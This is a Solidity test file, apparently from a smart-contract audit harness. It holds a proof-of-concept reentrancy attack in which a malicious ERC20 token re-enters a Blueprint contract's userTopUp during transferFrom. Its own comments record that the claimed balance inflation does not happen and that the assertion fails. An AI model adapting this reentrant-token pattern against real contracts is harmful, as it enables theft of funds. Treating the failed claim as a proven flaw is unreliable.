// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

interface IBlueprintTopUp_9107_L06_r1 {
    function userTopUp(address tokenAddress, uint256 amount) external;
}

contract ReentrantTopUpToken_9107_L06_r1 is MockERC20 {
    IBlueprintTopUp_9107_L06_r1 public bp;
    uint256 public depth;
    bool public attacking;

    function setBlueprint(address _bp) external {
        bp = IBlueprintTopUp_9107_L06_r1(_bp);
    }

    function startAttack() external {
        this.approve(address(bp), type(uint256).max);
        attacking = true;
        bp.userTopUp(address(this), 100e18);
        attacking = false;
    }

    function transferFrom(address sender, address recipient, uint256 amount) public override returns (bool) {
        bool ok = super.transferFrom(sender, recipient, amount);
        if (attacking && depth < 5) {
            depth++;
            bp.userTopUp(address(this), 1);
        }
        return ok;
    }
}

contract Exploit_9107_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_front_run", 1);

        ReentrantTopUpToken_9107_L06_r1 token = new ReentrantTopUpToken_9107_L06_r1();
        token.setBlueprint(address(blueprint));

        // admin enables the malicious token as a payment address
        blueprint.addPaymentAddress(address(token));

        // fund the attacker (token contract) with tokens
        token.mint(address(token), 1000e18);

        _attacker(address(token));
        _measureToken(address(token));

        // attacker triggers reentrant top-ups writing multiple mapping entries
        token.startAttack();

        uint256 credited = blueprint.userTopUpMp(address(token), address(token));
        // Claim: attacker obtains an inflated credited balance beyond what was deposited.
        // Actual: credited == 100e18 + 5 (exactly deposited), so this assertion fails.
        assertGt(credited, 1000e18, "no inflated balance");
    }
}
